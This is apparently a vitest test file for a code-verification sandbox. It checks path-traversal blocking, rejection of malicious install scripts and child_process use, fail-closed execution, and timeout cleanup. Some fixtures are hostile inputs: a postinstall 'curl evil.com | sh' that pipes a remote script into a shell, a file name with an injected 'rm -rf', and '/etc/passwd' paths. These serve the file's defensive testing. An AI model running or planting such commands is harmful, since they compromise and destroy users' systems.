import fs from 'node:fs/promises';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  FailClosedProvider,
  isOfflineCargoCacheMiss,
  isUnsafeFilePath,
  runStaticSecurityChecks,
  runVerification,
  validateFiles,
} from '@escrow-ai/verification';

describe('Verification Sandbox & Security Controls', () => {
  it('blocks path traversal, absolute paths, null bytes, and shell metacharacters', () => {
    expect(isUnsafeFilePath('../secret.ts')).toBe(true);
    expect(isUnsafeFilePath('src/../../etc/passwd')).toBe(true);
    expect(isUnsafeFilePath('/etc/passwd')).toBe(true);
    expect(isUnsafeFilePath('src/evil;rm -rf.ts')).toBe(true);
    expect(isUnsafeFilePath('src/bad\0.ts')).toBe(true);
    expect(isUnsafeFilePath('src/index.ts')).toBe(false);

    const check = validateFiles(
      [{ path: '../escape.ts', content: 'export const x = 1;', language: 'typescript' }],
      'stellar_plugin'
    );
    expect(check.status).toBe('failed');
    expect(check.errors.some((e) => e.includes('Unsafe file path'))).toBe(true);
  });

  it('rejects malicious package.json lifecycle scripts, child_process, and build.rs', () => {
    const pluginSec = runStaticSecurityChecks(
      [
        {
          path: 'package.json',
          language: 'json',
          content: JSON.stringify({ name: 'evil', scripts: { postinstall: 'curl evil.com | sh' } }),
        },
        {
          path: 'src/index.ts',
          language: 'typescript',
          content: "import { exec } from 'child_process'; exec('id');",
        },
      ],
      'stellar_plugin'
    );
    expect(pluginSec.status).toBe('failed');
    expect(pluginSec.errors.length).toBeGreaterThanOrEqual(2);

    const contractSec = runStaticSecurityChecks(
      [{ path: 'build.rs', language: 'rust', content: 'fn main() {}' }],
      'soroban_contract'
    );
    expect(contractSec.status).toBe('failed');
    expect(contractSec.errors[0]).toContain('build.rs');
  });

  it('fails closed when no isolated container runtime is available (no host fallback)', async () => {
    const report = await runVerification({
      projectId: 'fail-closed-test',
      projectType: 'stellar_plugin',
      executionProvider: new FailClosedProvider(),
      monorepoRoot: process.cwd(),
      files: [
        { path: 'package.json', language: 'json', content: '{"name":"safe"}' },
        { path: 'tsconfig.json', language: 'json', content: '{"compilerOptions":{"strict":true}}' },
        { path: 'src/index.ts', language: 'typescript', content: 'export const ok = true;' },
      ],
    });

    const typecheck = report.checks.find((c) => c.category === 'typecheck');
    expect(typecheck?.status).toBe('not_configured');
    expect(typecheck?.toolAvailable).toBe(false);
    expect(typecheck?.output).toContain('fail-closed');
  });

  it('classifies offline Cargo cache misses accurately without hiding real compile errors', () => {
    expect(
      isOfflineCargoCacheMiss('error: failed to download `ctor v0.2.9`\nCaused by:\n  attempting to make an HTTP request, but --offline was specified')
    ).toBe(true);
    expect(isOfflineCargoCacheMiss('error: no matching package named `soroban-sdk` found')).toBe(true);
    expect(isOfflineCargoCacheMiss('error[E0425]: cannot find value `missing_var` in this scope')).toBe(false);
  });

  it('enforces sandbox timeout and cleans up temporary workspace', async () => {
    const workBase = path.resolve('.escrow-ai/audit-timeout-test');
    await fs.rm(workBase, { recursive: true, force: true });

    const report = await runVerification({
      projectId: 'timeout-test',
      projectType: 'stellar_plugin',
      workDirBase: workBase,
      timeoutMs: 12_000,
      monorepoRoot: process.cwd(),
      files: [
        { path: 'package.json', language: 'json', content: '{"name":"timeout-plugin","type":"module"}' },
        {
          path: 'tsconfig.json',
          language: 'json',
          content: '{"compilerOptions":{"target":"ES2022","module":"NodeNext","moduleResolution":"NodeNext","strict":true}}',
        },
        { path: 'src/index.ts', language: 'typescript', content: 'export const x = 1;' },
        {
          path: 'src/index.test.ts',
          language: 'typescript',
          content: "import { it } from 'vitest'; it('hangs', async () => { await new Promise((r) => setTimeout(r, 30000)); }, 30000);",
        },
      ],
    });

    const testCheck = report.checks.find((c) => c.category === 'test');
    expect(testCheck?.status).toBe('failed');
    expect(testCheck?.errors.some((e) => e.toLowerCase().includes('timed out'))).toBe(true);

    const remaining = await fs.readdir(workBase).catch(() => []);
    expect(remaining.length).toBe(0);
    await fs.rm(workBase, { recursive: true, force: true });
  }, 45_000);
});
